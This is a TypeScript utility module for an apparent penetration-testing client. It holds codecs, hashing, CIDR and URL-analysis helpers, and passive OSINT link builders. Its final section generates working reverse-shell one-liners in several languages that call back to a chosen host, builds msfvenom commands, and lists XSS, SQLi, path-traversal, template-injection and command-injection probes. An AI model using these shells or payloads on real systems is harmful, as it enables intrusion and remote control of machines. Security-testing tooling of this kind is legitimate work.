// Pure logic for the operator client tools (Web/Recon, Exploit and the two Encoding/Crypto
// essentials). Everything here is a pure function of its inputs — no network, no DOM — so it
// is unit-tested on its own (utils/opsTools.test.ts). The React components are thin wrappers.
//
// The recon helpers are PASSIVE by design: they build queries against third-party sources
// (certificate logs, web archives, search engines) and never contact the target themselves.

// ------------------------------------------------------------------ encoding / recipe bench

export type Codec =
  | 'base64-encode' | 'base64-decode'
  | 'hex-encode' | 'hex-decode'
  | 'url-encode' | 'url-decode'
  | 'binary-encode' | 'binary-decode'
  | 'rot13' | 'reverse'
  | 'xor-hex';

export function b64Encode(s: string): string {
  const bytes = new TextEncoder().encode(s);
  let bin = '';
  for (const b of bytes) bin += String.fromCharCode(b);
  return btoa(bin);
}

export function b64Decode(s: string): string {
  const bin = atob(s.trim());
  const bytes = Uint8Array.from(bin, (c) => c.charCodeAt(0));
  return new TextDecoder().decode(bytes);
}

export function hexEncode(s: string): string {
  return Array.from(new TextEncoder().encode(s))
    .map((b) => b.toString(16).padStart(2, '0'))
    .join('');
}

export function hexDecode(s: string): string {
  const clean = s.replace(/0x|[\s:]/g, '');
  if (clean.length % 2) throw new Error('hex needs an even number of digits');
  if (/[^0-9a-fA-F]/.test(clean)) throw new Error('not valid hex');
  const bytes = new Uint8Array(clean.length / 2);
  for (let i = 0; i < bytes.length; i++) bytes[i] = parseInt(clean.substr(i * 2, 2), 16);
  return new TextDecoder().decode(bytes);
}

export function rot13(s: string): string {
  return s.replace(/[a-z]/gi, (c) => {
    const base = c <= 'Z' ? 65 : 97;
    return String.fromCharCode(((c.charCodeAt(0) - base + 13) % 26) + base);
  });
}

export function toBinary(s: string): string {
  return Array.from(new TextEncoder().encode(s))
    .map((b) => b.toString(2).padStart(8, '0'))
    .join(' ');
}

export function fromBinary(s: string): string {
  const groups = s.trim().split(/\s+/);
  const bytes = Uint8Array.from(groups, (g) => parseInt(g, 2));
  return new TextDecoder().decode(bytes);
}

export function xorHex(s: string, keyHex: string): string {
  const key = keyHex.replace(/\s/g, '');
  if (!key || /[^0-9a-fA-F]/.test(key) || key.length % 2) throw new Error('key must be hex bytes');
  const keyBytes = key.match(/../g)!.map((h) => parseInt(h, 16));
  const data = new TextEncoder().encode(s);
  return Array.from(data)
    .map((b, i) => (b ^ keyBytes[i % keyBytes.length]).toString(16).padStart(2, '0'))
    .join('');
}

/** Apply a chain of codecs, left to right. The error names the step that failed. */
export function runRecipe(input: string, steps: Array<{ codec: Codec; arg?: string }>): string {
  let out = input;
  steps.forEach((step, i) => {
    try {
      switch (step.codec) {
        case 'base64-encode': out = b64Encode(out); break;
        case 'base64-decode': out = b64Decode(out); break;
        case 'hex-encode': out = hexEncode(out); break;
        case 'hex-decode': out = hexDecode(out); break;
        case 'url-encode': out = encodeURIComponent(out); break;
        case 'url-decode': out = decodeURIComponent(out); break;
        case 'binary-encode': out = toBinary(out); break;
        case 'binary-decode': out = fromBinary(out); break;
        case 'rot13': out = rot13(out); break;
        case 'reverse': out = [...out].reverse().join(''); break;
        case 'xor-hex': out = xorHex(out, step.arg || ''); break;
      }
    } catch (e) {
      throw new Error(`step ${i + 1} (${step.codec}): ${(e as Error).message}`);
    }
  });
  return out;
}

// --------------------------------------------------------------------------- hashing / id

export function crc32(s: string): string {
  const bytes = new TextEncoder().encode(s);
  let crc = 0xffffffff;
  for (const b of bytes) {
    crc ^= b;
    for (let k = 0; k < 8; k++) crc = (crc >>> 1) ^ (0xedb88320 & -(crc & 1));
  }
  return ((crc ^ 0xffffffff) >>> 0).toString(16).padStart(8, '0');
}

/** Compact, correct MD5 (not provided by SubtleCrypto, still common in CTF). */
export function md5(input: string): string {
  function toBytes(str: string): number[] {
    return Array.from(new TextEncoder().encode(str));
  }
  const rotl = (x: number, c: number) => (x << c) | (x >>> (32 - c));
  const add = (a: number, b: number) => (a + b) | 0;
  const S = [7, 12, 17, 22, 5, 9, 14, 20, 4, 11, 16, 23, 6, 10, 15, 21];
  const K: number[] = [];
  for (let i = 0; i < 64; i++) K[i] = Math.floor(Math.abs(Math.sin(i + 1)) * 2 ** 32) | 0;

  const bytes = toBytes(input);
  const origLenBits = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  // 64-bit little-endian length. The high 32 bits are 0 for any input this tool handles;
  // never use `>>> 32`, which JS evaluates as `>>> 0` and would repeat the low bytes.
  for (let i = 0; i < 8; i++) bytes.push(i < 4 ? (origLenBits >>> (8 * i)) & 0xff : 0);

  let [a0, b0, c0, d0] = [0x67452301, 0xefcdab89, 0x98badcfe, 0x10325476];
  for (let off = 0; off < bytes.length; off += 64) {
    const M: number[] = [];
    for (let i = 0; i < 16; i++)
      M[i] = bytes[off + i * 4] | (bytes[off + i * 4 + 1] << 8) |
             (bytes[off + i * 4 + 2] << 16) | (bytes[off + i * 4 + 3] << 24);
    let [A, B, C, D] = [a0, b0, c0, d0];
    for (let i = 0; i < 64; i++) {
      let F: number, g: number;
      if (i < 16) { F = (B & C) | (~B & D); g = i; }
      else if (i < 32) { F = (D & B) | (~D & C); g = (5 * i + 1) % 16; }
      else if (i < 48) { F = B ^ C ^ D; g = (3 * i + 5) % 16; }
      else { F = C ^ (B | ~D); g = (7 * i) % 16; }
      F = add(add(add(F, A), K[i]), M[g]);
      A = D; D = C; C = B;
      B = add(B, rotl(F, S[(Math.floor(i / 16) * 4) + (i % 4)]));
    }
    a0 = add(a0, A); b0 = add(b0, B); c0 = add(c0, C); d0 = add(d0, D);
  }
  const hex = (n: number) =>
    Array.from({ length: 4 }, (_, i) => ((n >>> (8 * i)) & 0xff).toString(16).padStart(2, '0')).join('');
  return hex(a0) + hex(b0) + hex(c0) + hex(d0);
}

/** Likely hash types for a value, by length and alphabet. Ordered most to least likely. */
export function identifyHash(value: string): string[] {
  const v = value.trim();
  const out: string[] = [];
  if (/^[a-f0-9]+$/i.test(v)) {
    const byLen: Record<number, string[]> = {
      32: ['MD5', 'NTLM', 'MD4'],
      40: ['SHA-1'],
      56: ['SHA-224'],
      64: ['SHA-256'],
      96: ['SHA-384'],
      128: ['SHA-512'],
      8: ['CRC-32'],
    };
    out.push(...(byLen[v.length] || []));
  }
  if (/^\$2[aby]\$\d{2}\$/.test(v)) out.push('bcrypt');
  if (/^\$1\$/.test(v)) out.push('md5crypt');
  if (/^\$6\$/.test(v)) out.push('sha512crypt');
  if (/^\$5\$/.test(v)) out.push('sha256crypt');
  // Only call it Base64 when it is not already a plausible hex digest (hex is valid Base64 too).
  if (/^[A-Za-z0-9+/]+={0,2}$/.test(v) && v.length % 4 === 0 && v.length >= 16 && /[G-Zg-z+/=]/.test(v))
    out.push('Base64 (not a hash)');
  return out.length ? out : ['unknown'];
}

/** SHA digests via the platform (browser WebCrypto / Node webcrypto). */
export async function sha(algo: 'SHA-1' | 'SHA-256' | 'SHA-512', s: string): Promise<string> {
  const buf = await crypto.subtle.digest(algo, new TextEncoder().encode(s));
  return Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join('');
}

// --------------------------------------------------------------------------- CIDR / subnet

function ipToInt(ip: string): number {
  const parts = ip.split('.').map(Number);
  if (parts.length !== 4 || parts.some((p) => !Number.isInteger(p) || p < 0 || p > 255))
    throw new Error(`not an IPv4 address: ${ip}`);
  return ((parts[0] << 24) | (parts[1] << 16) | (parts[2] << 8) | parts[3]) >>> 0;
}

function intToIp(n: number): string {
  return [(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join('.');
}

export interface CidrInfo {
  network: string;
  broadcast: string;
  first: string;
  last: string;
  mask: string;
  prefix: number;
  count: number;
}

export function parseCidr(input: string): CidrInfo {
  const [ip, bitsRaw] = input.trim().split('/');
  const bits = bitsRaw === undefined ? 32 : Number(bitsRaw);
  if (!Number.isInteger(bits) || bits < 0 || bits > 32) throw new Error('prefix must be 0–32');
  const addr = ipToInt(ip);
  const mask = bits === 0 ? 0 : (0xffffffff << (32 - bits)) >>> 0;
  const network = (addr & mask) >>> 0;
  const broadcast = (network | (~mask >>> 0)) >>> 0;
  const count = 2 ** (32 - bits);
  const hostFirst = bits >= 31 ? network : (network + 1) >>> 0;
  const hostLast = bits >= 31 ? broadcast : (broadcast - 1) >>> 0;
  return {
    network: intToIp(network),
    broadcast: intToIp(broadcast),
    first: intToIp(hostFirst),
    last: intToIp(hostLast),
    mask: intToIp(mask),
    prefix: bits,
    count,
  };
}

/** Expand a CIDR to a list of addresses, capped so the UI never freezes. */
export function expandCidr(input: string, cap = 1024): { addresses: string[]; truncated: boolean } {
  const info = parseCidr(input);
  const start = ipToInt(info.network);
  const total = info.count;
  const n = Math.min(total, cap);
  const addresses: string[] = [];
  for (let i = 0; i < n; i++) addresses.push(intToIp((start + i) >>> 0));
  return { addresses, truncated: total > cap };
}

// --------------------------------------------------------------------------- URL analysis

export interface UrlParam { key: string; value: string; decoded: string; sinks: string[] }
export interface UrlAnalysis {
  scheme: string;
  host: string;
  port: string;
  path: string;
  params: UrlParam[];
  notes: string[];
}

const SINK_HINTS: Array<[RegExp, string]> = [
  [/^(url|uri|redirect|next|return|dest|target|callback|continue|r|u)$/i, 'open-redirect / SSRF'],
  [/^(file|path|page|template|include|doc|folder|load|read)$/i, 'LFI / path traversal'],
  [/^(id|cat|category|product|user|order|sort|search|q|query|name)$/i, 'SQLi / injection'],
  [/^(cmd|exec|command|run|ping|host|ip)$/i, 'command injection'],
  [/^(data|img|src|avatar|image)$/i, 'SSRF'],
];

export function analyzeUrl(raw: string): UrlAnalysis {
  const u = new URL(raw);
  const params: UrlParam[] = [];
  u.searchParams.forEach((value, key) => {
    let decoded = value;
    try { decoded = decodeURIComponent(value); } catch { /* leave as-is */ }
    const sinks = SINK_HINTS.filter(([re]) => re.test(key)).map(([, label]) => label);
    if (/\.\.(\/|%2f)/i.test(decoded)) sinks.push('path traversal in value');
    if (/^https?:\/\//i.test(decoded)) sinks.push('absolute URL in value (SSRF)');
    params.push({ key, value, decoded, sinks });
  });
  const notes: string[] = [];
  if (u.username || u.password) notes.push('URL carries credentials in userinfo.');
  if (u.hash) notes.push(`Fragment present: ${u.hash}`);
  if (params.length === 0) notes.push('No query parameters to test.');
  return {
    scheme: u.protocol.replace(':', ''),
    host: u.hostname,
    port: u.port || (u.protocol === 'https:' ? '443' : '80'),
    path: u.pathname,
    params,
    notes,
  };
}

// ------------------------------------------------------------- passive OSINT (third-party only)

export interface ReconQuery { source: string; url: string; note: string }

/** Passive recon links for a domain. Every one queries a THIRD PARTY, never the target. */
export function passiveRecon(domain: string): ReconQuery[] {
  const d = domain.trim().replace(/^https?:\/\//, '').replace(/\/.*$/, '').toLowerCase();
  if (!/^[a-z0-9.-]+\.[a-z]{2,}$/.test(d)) throw new Error('enter a bare domain, e.g. example.com');
  const q = encodeURIComponent(d);
  return [
    { source: 'crt.sh', url: `https://crt.sh/?q=%25.${q}`,
      note: 'Subdomains from public certificate transparency logs.' },
    { source: 'Wayback Machine', url: `https://web.archive.org/cdx/search/cdx?url=*.${q}/*&output=text&fl=original&collapse=urlkey&limit=5000`,
      note: 'Historical URLs archived by the Internet Archive.' },
    { source: 'Google dork — subdomains', url: `https://www.google.com/search?q=${encodeURIComponent(`site:*.${d} -www`)}`,
      note: 'Indexed subdomains, via the search engine only.' },
    { source: 'Google dork — files', url: `https://www.google.com/search?q=${encodeURIComponent(`site:${d} ext:pdf OR ext:xls OR ext:doc OR ext:txt`)}`,
      note: 'Exposed documents already indexed.' },
    { source: 'DNS history (ViewDNS)', url: `https://viewdns.info/iphistory/?domain=${q}`,
      note: 'Historical A records — find origin IPs behind a CDN.' },
    { source: 'Shodan', url: `https://www.shodan.io/search?query=hostname%3A${q}`,
      note: 'Hosts and services Shodan already scanned.' },
    { source: 'Censys', url: `https://search.censys.io/search?resource=hosts&q=${q}`,
      note: 'Certificates and hosts from Censys scans.' },
    { source: 'Google — login portals', url: `https://www.google.com/search?q=${encodeURIComponent(`site:${d} inurl:login OR inurl:admin OR inurl:signin`)}`,
      note: 'Authentication surfaces already indexed.' },
  ];
}

export const OPSEC_NOTES = [
  'Passive only: these open third-party sites, not the target — the target sees nothing.',
  'Route your browser through a VPN or SOCKS proxy for non-attribution before you open them.',
  'Keep active scanning (nmap, nuclei, ffuf) for in-scope targets you are authorized to test.',
];

// --------------------------------------------------------------------- reverse shells / payloads

export type ShellKind = 'bash' | 'bash-i' | 'python3' | 'nc-mkfifo' | 'php' | 'powershell' | 'perl';

export function reverseShell(kind: ShellKind, lhost: string, lport: string): string {
  const h = lhost.trim() || 'LHOST';
  const p = (lport.trim() || 'LPORT').replace(/[^\d]/g, '') || 'LPORT';
  const map: Record<ShellKind, string> = {
    'bash': `bash -c 'bash -i >& /dev/tcp/${h}/${p} 0>&1'`,
    'bash-i': `0<&196;exec 196<>/dev/tcp/${h}/${p}; sh <&196 >&196 2>&196`,
    'python3': `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("${h}",${p}));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])'`,
    'nc-mkfifo': `rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${h} ${p} >/tmp/f`,
    'php': `php -r '$s=fsockopen("${h}",${p});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    'powershell': `powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('${h}',${p});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sj=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sj,0,$sj.Length);$s.Flush()}"`,
    'perl': `perl -e 'use Socket;$i="${h}";$p=${p};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'`,
  };
  return map[kind];
}

export function msfvenomCommand(opts: {
  payload: string; lhost: string; lport: string; format: string;
}): string {
  const h = opts.lhost.trim() || 'LHOST';
  const p = (opts.lport.trim() || 'LPORT').replace(/[^\d]/g, '') || 'LPORT';
  return `msfvenom -p ${opts.payload} LHOST=${h} LPORT=${p} -f ${opts.format} -o payload.${opts.format}`;
}

export interface PayloadGroup { category: string; note: string; payloads: string[] }

// Teaching payloads for authorized testing — classic detectors, not weaponised exploits.
export const PAYLOAD_LIBRARY: PayloadGroup[] = [
  { category: 'XSS', note: 'Reflected/stored detectors.', payloads: [
    `<script>alert(document.domain)</script>`,
    `"><img src=x onerror=alert(1)>`,
    `javascript:alert(1)`,
    `'"><svg/onload=alert(1)>`,
  ] },
  { category: 'SQLi', note: 'Boolean/error/union probes.', payloads: [
    `' OR '1'='1`,
    `' OR 1=1-- -`,
    `1' ORDER BY 1-- -`,
    `' UNION SELECT NULL-- -`,
  ] },
  { category: 'LFI / traversal', note: 'Path traversal reach.', payloads: [
    `../../../../etc/passwd`,
    `....//....//....//etc/passwd`,
    `/etc/passwd%00`,
    `php://filter/convert.base64-encode/resource=index.php`,
  ] },
  { category: 'SSTI', note: 'Template-engine probes.', payloads: [
    `{{7*7}}`,
    `${'${7*7}'}`,
    `<%= 7*7 %>`,
    `#{7*7}`,
  ] },
  { category: 'Command injection', note: 'Separator probes.', payloads: [
    `; id`,
    `| id`,
    `$(id)`,
    "`id`",
  ] },
];
